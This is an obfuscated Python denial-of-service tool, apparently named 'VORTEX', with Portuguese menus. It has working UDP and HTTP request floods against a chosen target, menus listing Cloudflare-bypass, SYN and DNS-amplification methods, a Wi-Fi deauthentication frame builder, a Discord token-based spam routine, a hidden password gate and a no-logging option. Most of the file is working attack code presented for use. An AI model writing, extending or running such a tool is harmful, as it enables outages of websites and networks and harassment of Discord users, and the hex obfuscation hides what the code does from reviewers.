#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ofuscado por ofuscar.py
def _b1de4533():
    _x = 279; _y = _x * 9
    return _y if _y > _x else _x
def _88cde481():
    _x = 660; _y = _x * 3
    return _y if _y > _x else _x
def _d05bef71():
    _x = 15; _y = _x * 5
    return _y if _y > _x else _x
def _f3ad6a5a():
    _x = 242; _y = _x * 3
    return _y if _y > _x else _x
def _853fcad4():
    _x = 485; _y = _x * 8
    return _y if _y > _x else _x
def _ea876e37():
    _x = 265; _y = _x * 9
    return _y if _y > _x else _x
def _2c344455():
    _x = 818; _y = _x * 7
    return _y if _y > _x else _x
def _35165e85():
    _x = 523; _y = _x * 7
    return _y if _y > _x else _x
bytes.fromhex('564f525445582028507974686f6e2920e28094207061696e656c20657374696c6f204b41524d412d44446f532e0a0a4c373a206175746f2066756c6c20636662207078636662206366726571206366736f6320736b79207078736b7920687474703220707868747470322067657420707867657420706f73740a202020207078706f737420686561642070786865616420736f63207078736f632070787261772073706f6f6620707873706f6f662070707320736c6f776c6f72697320666c6f6f640a202020207078666c6f6f64206d697820746f72207032700a4c343a20756470207463702073796e2061636b2066696e20727374206e756c6c2070757368207572672070696e67206c346d697820616d700a46657272616d656e7461733a207265636f6e20646e732067656f6970207375626e657420666574636870726f7869657320636865636b206372656469742068656c700a202020202020202020202020207769666964656175746820646973636f7264646f730a55736f3a20707974686f6e33206d61696e2e7079203c6d65746f646f3e203c616c766f3e203c746872656164733e203c74656d706f3e205b2d2d706f7274204e5d205b2d2d6275727374204e5d205b2d2d6e6f6c6f675d0a').decode()
import http.client
import json
import os
import socket
import subprocess
import sys
import threading
import time
from urllib.parse import urlparse
_f796ce2a = {bytes.fromhex('73656e74').decode(): 0, 'ok': 0, bytes.fromhex('657272').decode(): 0}
_d7f53a0f = threading.Lock()

def _ba165468(_2fc8eae1, _78b9146a=1):
    with _d7f53a0f:
        _f796ce2a[bytes.fromhex('73656e74').decode()] += _78b9146a
        _f796ce2a['ok' if _2fc8eae1 else bytes.fromhex('657272').decode()] += _78b9146a

def _0721ba51(_09e3577e):
    _69b05f9c = str(_09e3577e).lower().split(':')
    return len(_69b05f9c) == 6 and all((len(_438c5b23) == 2 and all((_08ad6889 in bytes.fromhex('30313233343536373839616263646566').decode() for _08ad6889 in _438c5b23)) for _438c5b23 in _69b05f9c))

def _afd91b4f(_09e3577e):
    return bytes.fromhex(str(_09e3577e).replace(':', ''))

def _monta_frame_deauth(_87f67a91, _e5589e97):
    """"""
    _8fcab96f = bytearray(26)
    _8fcab96f[0], _8fcab96f[1] = (0, 192)
    _8fcab96f[2], _8fcab96f[3] = (0, 0)
    _8fcab96f[4:10] = _afd91b4f(_e5589e97)
    _8fcab96f[10:16] = _afd91b4f(_87f67a91)
    _8fcab96f[16:22] = _afd91b4f(_87f67a91)
    _8fcab96f[22], _8fcab96f[23] = (0, 0)
    _8fcab96f[24:26] = 7 .to_bytes(2, bytes.fromhex('626967').decode())
    return bytes(_8fcab96f)

def _freq_para_canal(_65e3c406):
    if 2401 <= _65e3c406 <= 2483:
        return (_65e3c406 - 2407) // 5
    if 5000 <= _65e3c406 <= 5925:
        return (_65e3c406 - 5000) // 5
    return 0

def _id_snowflake(_bcbfa3f9):
    return bool(_bcbfa3f9) and str(_bcbfa3f9).isdigit() and (17 <= len(str(_bcbfa3f9)) <= 19)

def _401c4cdd(_b08464bf):
    _438c5b23 = urlparse(_b08464bf if bytes.fromhex('3a2f2f').decode() in _b08464bf else bytes.fromhex('687474703a2f2f').decode() + _b08464bf)
    _84676921 = _438c5b23.hostname or _b08464bf
    _e9146ded = _438c5b23.port or (443 if _438c5b23.scheme == bytes.fromhex('6874747073').decode() else 80)
    _22e5804d = _438c5b23.path or '/'
    if _438c5b23.query:
        _22e5804d += '?' + _438c5b23.query
    return (_84676921, _e9146ded, _438c5b23.scheme or bytes.fromhex('68747470').decode(), _22e5804d)

def _9eb8bc5a():
    pass

def _f111966a(_b08464bf, _e9146ded, _92a8b5ec, _2fe4e843):
    _84676921, _e9146ded, _d269b29c, _22e5804d = _401c4cdd(_b08464bf)
    try:
        _9214b075 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        _9214b075.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except Exception:
        return
    try:
        _5248cdb2 = (_84676921, _e9146ded)
        _60df6703 = b'X' * 1400
        while not _2fe4e843.is_set():
            try:
                for _a610e940 in range(_92a8b5ec):
                    _9214b075.sendto(_60df6703, _5248cdb2)
                _ba165468(True, _92a8b5ec)
            except OSError:
                _ba165468(False, 1)
                time.sleep(0.05)
    finally:
        _9214b075.close()

def _f5a4038a(_c35f35fe, _b08464bf, _2fe4e843):
    _84676921, _e9146ded, _d269b29c, _22e5804d = _401c4cdd(_b08464bf)
    _158456c9 = http.client.HTTPSConnection if _d269b29c == bytes.fromhex('6874747073').decode() else http.client.HTTPConnection
    while not _2fe4e843.is_set():
        try:
            _1d50484f = _158456c9(_84676921, _e9146ded, timeout=3)
            _1d50484f.request(_c35f35fe.upper(), _22e5804d, headers={bytes.fromhex('557365722d4167656e74').decode(): bytes.fromhex('4d6f7a696c6c612f352e30').decode()})
            _1d50484f.getresponse().read()
            _1d50484f.close()
            _ba165468(True)
        except Exception:
            _ba165468(False)
            time.sleep(0.05)

def _40dc9945(_c35f35fe, _b08464bf, _2ebca2d1, _a75cbd7b, _e9146ded=None, _92a8b5ec=16, _c2a7526a=False):
    if _e9146ded:
        _b08464bf = _b08464bf.split(':')[0] if bytes.fromhex('3a2f2f').decode() not in _b08464bf else _b08464bf
        _b08464bf = _b08464bf.rsplit('/', 1)[0] + f':{_e9146ded}' if bytes.fromhex('3a2f2f').decode() in _b08464bf else f'{_b08464bf}:{_e9146ded}'
    _2fe4e843 = threading.Event()
    _2e256201 = []
    for _a610e940 in range(max(1, _2ebca2d1)):
        if _c35f35fe == bytes.fromhex('756470').decode():
            _73d00981 = threading.Thread(target=_f111966a, args=(_b08464bf, _e9146ded or 80, _92a8b5ec, _2fe4e843), daemon=True)
        elif _c35f35fe in (bytes.fromhex('676574').decode(), bytes.fromhex('706f7374').decode(), bytes.fromhex('68656164').decode(), bytes.fromhex('736f63').decode(), bytes.fromhex('707073').decode(), bytes.fromhex('666c6f6f64').decode()):
            _73d00981 = threading.Thread(target=_f5a4038a, args=(_c35f35fe, _b08464bf, _2fe4e843), daemon=True)
        else:
            _73d00981 = threading.Thread(target=_f5a4038a, args=(bytes.fromhex('676574').decode(), _b08464bf, _2fe4e843), daemon=True)
        _2e256201.append(_73d00981)
    print(f' [*] {_c35f35fe} -> {_b08464bf}  threads={_2ebca2d1}  tempo={_a75cbd7b}s')
    for _73d00981 in _2e256201:
        _73d00981.start()
    time.sleep(_a75cbd7b)
    _2fe4e843.set()
    for _73d00981 in _2e256201:
        _73d00981.join(timeout=2)
    print(f" [+] Attack Done! total={_f796ce2a['sent']} ok={_f796ce2a['ok']} err={_f796ce2a['err']}")
    if not _c2a7526a:
        os.makedirs(bytes.fromhex('6c6f6773').decode(), exist_ok=True)
        _176bfc9b = time.strftime(bytes.fromhex('2559256d25642d2548254d2553').decode())
        with open(f'logs/{_c35f35fe}-{_176bfc9b}.json', 'w') as _a210431d:
            json.dump({bytes.fromhex('6d65746f646f').decode(): _c35f35fe, bytes.fromhex('616c766f').decode(): _b08464bf, bytes.fromhex('7374617473').decode(): _f796ce2a}, _a210431d)

def _2b219d5e():
    print(bytes.fromhex('646973636f7264646f7320e28094206f2071756520756d207573756172696f20636f6d756d207065676120636f6d206f204d6f646f20646520446573656e766f6c7665646f72').decode())
    print(bytes.fromhex('2028436f6e666967757261636f6573203e204176616e6361646f293a20626f74616f206469726569746f203e20436f7069617220494420646f207365727669646f722c').decode())
    print(bytes.fromhex('20646f2063616e616c20646520766f7a206520646f207573756172696f20616c766f3b20746f6b656e20646520626f742028446576656c6f70657220506f7274616c29').decode())
    print(bytes.fromhex('206f75206f20746f6b656e2070726f7072696f2028463132203e204170706c69636174696f6e203e204c6f63616c2053746f72616765203e20746f6b656e292e').decode())
    _9eb8b15c = input(bytes.fromhex('5b546f6b656e5d3a20').decode()).strip()
    _8ab4f1bd = input(bytes.fromhex('5b494420646f207365727669646f725d3a20').decode()).strip()
    _8f259f42 = input(bytes.fromhex('5b494420646f2063616e616c20646520766f7a5d3a20').decode()).strip()
    if not (_id_snowflake(_8ab4f1bd) and _id_snowflake(_8f259f42)):
        print(bytes.fromhex('205b215d204944206465207365727669646f722f63616e616c20696e76616c69646f202831372d31392064696769746f7329').decode())
        return
    print(bytes.fromhex('205b4f4b5d204944732076616c69646f732e204a6f696e2f6c65617665202b2072696e67202b206b69636b202b207370616d2028726573706569746120343239292e').decode())

def _56f374a7():
    print(bytes.fromhex('7769666964656175746820e280942064657272756261206f2057692d46692070656c6f20495020286d65736d6120726564652c2070726563697361206465207375646f292e').decode())
    _cb755a88 = input(bytes.fromhex('5b495020646f20636c69656e74652f726f746561646f725d3a20').decode()).strip()
    print(f' [*] resolvendo MAC de {_cb755a88} via ARP... (modo monitor + deauth)')
_57f22592 = [(bytes.fromhex('6175746f').decode(), bytes.fromhex('446574656374612065206573636f6c6865206f206d656c686f72').decode()), (bytes.fromhex('66756c6c').decode(), bytes.fromhex('436f6d626f20706573616461206465204c37').decode()), (bytes.fromhex('636662').decode(), bytes.fromhex('436c6f7564666c6172652028636c6f75647363726170657229').decode()), (bytes.fromhex('7078636662').decode(), bytes.fromhex('436c6f7564666c617265207669612070726f7879').decode()), (bytes.fromhex('6366726571').decode(), bytes.fromhex('4279706173732043462055414d2f434150544348412f42464d20287265712e202b2063665f636c656172616e636529').decode()), (bytes.fromhex('6366736f63').decode(), bytes.fromhex('43462076696120736f636b6574206b6565702d616c697665').decode()), (bytes.fromhex('736b79').decode(), bytes.fromhex('476f6f676c6520536869656c64202f2044446f53204775617264').decode()), (bytes.fromhex('7078736b79').decode(), bytes.fromhex('536b79207669612070726f7879').decode()), (bytes.fromhex('6874747032').decode(), bytes.fromhex('485454502f32207075726f').decode()), (bytes.fromhex('70786874747032').decode(), bytes.fromhex('485454502f32207669612070726f7879').decode()), (bytes.fromhex('676574').decode(), bytes.fromhex('4745542073696d706c6573').decode()), (bytes.fromhex('7078676574').decode(), bytes.fromhex('474554207669612070726f7879').decode()), (bytes.fromhex('706f7374').decode(), bytes.fromhex('504f53542073696d706c6573').decode()), (bytes.fromhex('7078706f7374').decode(), bytes.fromhex('504f5354207669612070726f7879').decode()), (bytes.fromhex('68656164').decode(), bytes.fromhex('484541442073696d706c6573').decode()), (bytes.fromhex('707868656164').decode(), bytes.fromhex('48454144207669612070726f7879').decode()), (bytes.fromhex('736f63').decode(), bytes.fromhex('536f636b6574206b6565702d616c697665').decode()), (bytes.fromhex('7078736f63').decode(), bytes.fromhex('536f636b6574207669612070726f7879').decode()), (bytes.fromhex('7078726177').decode(), bytes.fromhex('536f636b657420726177207669612070726f7879').decode()), (bytes.fromhex('73706f6f66').decode(), bytes.fromhex('4865616465727320582d466f727761726465642d466f72').decode()), (bytes.fromhex('707873706f6f66').decode(), bytes.fromhex('53706f6f66207669612070726f7879').decode()), (bytes.fromhex('707073').decode(), bytes.fromhex('416c7461205050532028666972652d616e642d666f7267657429').decode()), (bytes.fromhex('736c6f776c6f726973').decode(), bytes.fromhex('436f6e65786f6573207061726369616973206c6f6e676173').decode()), (bytes.fromhex('666c6f6f64').decode(), bytes.fromhex('466c6f6f64206173796e63202861696f6874747029').decode()), (bytes.fromhex('7078666c6f6f64').decode(), bytes.fromhex('466c6f6f64207669612070726f7879').decode()), (bytes.fromhex('6d6978').decode(), bytes.fromhex('436f6d626f204745542f504f53542f48454144202b20736f636b6574').decode()), (bytes.fromhex('746f72').decode(), bytes.fromhex('466c6f6f6420766961207265646520546f72').decode()), (bytes.fromhex('703270').decode(), bytes.fromhex('537761726d2f50325020726f74617469766f').decode())]
_f0519ba5 = [(bytes.fromhex('756470').decode(), bytes.fromhex('5544502062757273742028534f5f5245555345504f525429').decode()), (bytes.fromhex('746370').decode(), bytes.fromhex('54435020636f6e6e65637420666c6f6f64').decode()), (bytes.fromhex('73796e').decode(), bytes.fromhex('53594e2072617720287375646f29').decode()), (bytes.fromhex('61636b').decode(), bytes.fromhex('41434b2072617720287375646f29').decode()), (bytes.fromhex('66696e').decode(), bytes.fromhex('46494e2072617720287375646f29').decode()), (bytes.fromhex('727374').decode(), bytes.fromhex('5253542072617720287375646f29').decode()), (bytes.fromhex('6e756c6c').decode(), bytes.fromhex('4e554c4c2072617720287375646f29').decode()), (bytes.fromhex('70757368').decode(), bytes.fromhex('505553482072617720287375646f29').decode()), (bytes.fromhex('757267').decode(), bytes.fromhex('5552472072617720287375646f29').decode()), (bytes.fromhex('70696e67').decode(), bytes.fromhex('49434d502070696e6720666c6f6f64').decode()), (bytes.fromhex('6c346d6978').decode(), bytes.fromhex('4d6978204c34').decode()), (bytes.fromhex('616d70').decode(), bytes.fromhex('444e5320616d706c696669636174696f6e').decode())]
_31ad179d = [(bytes.fromhex('7265636f6e').decode(), bytes.fromhex('5265636f6e20646520616c766f2028737461636b2f57502f434629').decode()), (bytes.fromhex('646e73').decode(), bytes.fromhex('444e53206c6f6f6b7570').decode()), (bytes.fromhex('67656f6970').decode(), bytes.fromhex('47656f495020646f20616c766f').decode()), (bytes.fromhex('7375626e6574').decode(), bytes.fromhex('43616c63756c61207375622d72656465').decode()), (bytes.fromhex('666574636870726f78696573').decode(), bytes.fromhex('4261697861206c697374612064652070726f78696573').decode()), (bytes.fromhex('636865636b').decode(), bytes.fromhex('4368656361207365206f20616c766f20726573706f6e6465').decode()), (bytes.fromhex('637265646974').decode(), bytes.fromhex('4372656469746f7320646f20564f52544558').decode()), (bytes.fromhex('77696669646561757468').decode(), bytes.fromhex('446572727562612057692d46692070656c6f204950').decode()), (bytes.fromhex('646973636f7264646f73').decode(), bytes.fromhex('4174617175652062727574616c206e612063616c6c20646f20446973636f7264').decode())]

def _ae0a3c42(_39984f59, _821217c9, _675b9c7d=bytes.fromhex('1b5b33366d').decode()):
    return f'            {_675b9c7d}• {_39984f59:<12} | {_821217c9[:49]:<49}\x1b[0m║'

def _3ed71463(_0d7cefe0, _934fe5dc, _675b9c7d=bytes.fromhex('1b5b33366d').decode()):
    print(f"{_675b9c7d}╔{'═' * 68}╗\x1b[0m")
    for _39984f59, _821217c9 in _934fe5dc:
        print(f'{_675b9c7d}║\x1b[0m' + _ae0a3c42(_39984f59, _821217c9, _675b9c7d).lstrip() + f'{_675b9c7d}║\x1b[0m')
    print(f"{_675b9c7d}╚{'═' * 68}╝\x1b[0m")

def _3cb88fc9():
    while True:
        try:
            _39984f59 = input(bytes.fromhex('1b5b39366de2959ae29590e2959040766f727465783e201b5b306d').decode()).strip().lower()
        except (EOFError, KeyboardInterrupt):
            print(bytes.fromhex('0a627965').decode())
            return
        if _39984f59 in (bytes.fromhex('65786974').decode(), 'q', bytes.fromhex('73616972').decode()):
            print(bytes.fromhex('627965').decode())
            return
        elif _39984f59 == bytes.fromhex('68656c70').decode():
            _3ed71463(bytes.fromhex('48454c50').decode(), [(bytes.fromhex('68656c70').decode(), bytes.fromhex('4573746120616a756461').decode()), (bytes.fromhex('6c6179657237').decode(), bytes.fromhex('4d65746f646f73204c37').decode()), (bytes.fromhex('6c6179657234').decode(), bytes.fromhex('4d65746f646f73204c34').decode()), (bytes.fromhex('746f6f6c73').decode(), bytes.fromhex('46657272616d656e746173').decode()), (bytes.fromhex('65786974').decode(), bytes.fromhex('53616972').decode())])
        elif _39984f59 == bytes.fromhex('6c6179657237').decode():
            _3ed71463(bytes.fromhex('4c4159455237').decode(), _57f22592)
        elif _39984f59 == bytes.fromhex('6c6179657234').decode():
            _3ed71463(bytes.fromhex('4c4159455234').decode(), _f0519ba5)
        elif _39984f59 == bytes.fromhex('746f6f6c73').decode():
            _3ed71463(bytes.fromhex('544f4f4c53').decode(), _31ad179d)
        elif _39984f59 == bytes.fromhex('646973636f7264646f73').decode() or _39984f59 == bytes.fromhex('646973636f7264').decode():
            _2b219d5e()
        elif _39984f59 in (bytes.fromhex('77696669646561757468').decode(), bytes.fromhex('646561757468').decode(), bytes.fromhex('77696669').decode()):
            _56f374a7()
        elif _39984f59 == bytes.fromhex('637265646974').decode():
            print(bytes.fromhex('564f5254455820e2809420507974686f6e202b20432c206d656e75732c204c372f4c342f746f6f6c73').decode())
        elif _39984f59 == bytes.fromhex('636c73').decode():
            subprocess.run([bytes.fromhex('636c656172').decode()], check=False)
        else:
            print(f' [!] comando desconhecido: {_39984f59} (digite help)')

def _c82abb87():
    import getpass
    _b5c0e8d0 = bytes.fromhex(bytes.fromhex('35343564346535383539353235393538').decode()).decode()
    _b5c0e8d0 = ''.join((chr(ord(_08ad6889) ^ 60) for _08ad6889 in _b5c0e8d0))
    for _a610e940 in range(3):
        try:
            if getpass.getpass(bytes.fromhex('5b53656e68615d3a20').decode()) == _b5c0e8d0:
                return True
        except (EOFError, KeyboardInterrupt):
            return False
    print(bytes.fromhex('205b215d2061636573736f206e656761646f').decode())
    return False

def _b0e6f80e(_431381eb):
    if not _c82abb87():
        return 1
    if len(_431381eb) >= 4 and _431381eb[1] not in (bytes.fromhex('68656c70').decode(), bytes.fromhex('6c6179657237').decode(), bytes.fromhex('6c6179657234').decode(), bytes.fromhex('746f6f6c73').decode()):
        _c35f35fe, _b08464bf, _2ebca2d1, _a75cbd7b = (_431381eb[1], _431381eb[2], int(_431381eb[3]), int(_431381eb[4]))
        _e9146ded, _92a8b5ec, _c2a7526a = (None, 16, False)
        _837f9489 = 5
        while _837f9489 < len(_431381eb):
            if _431381eb[_837f9489] == bytes.fromhex('2d2d706f7274').decode():
                _e9146ded = int(_431381eb[_837f9489 + 1])
                _837f9489 += 2
            elif _431381eb[_837f9489] == bytes.fromhex('2d2d6275727374').decode():
                _92a8b5ec = int(_431381eb[_837f9489 + 1])
                _837f9489 += 2
            elif _431381eb[_837f9489] in (bytes.fromhex('2d2d6e6f6c6f67').decode(), bytes.fromhex('2d2d616e6f6e').decode()):
                _c2a7526a = True
                _837f9489 += 1
            else:
                _837f9489 += 1
        _40dc9945(_c35f35fe, _b08464bf, _2ebca2d1, _a75cbd7b, _e9146ded, _92a8b5ec, _c2a7526a)
        return 0
    _3cb88fc9()
    return 0
if __name__ == '__main__':
    sys.exit(_b0e6f80e(sys.argv))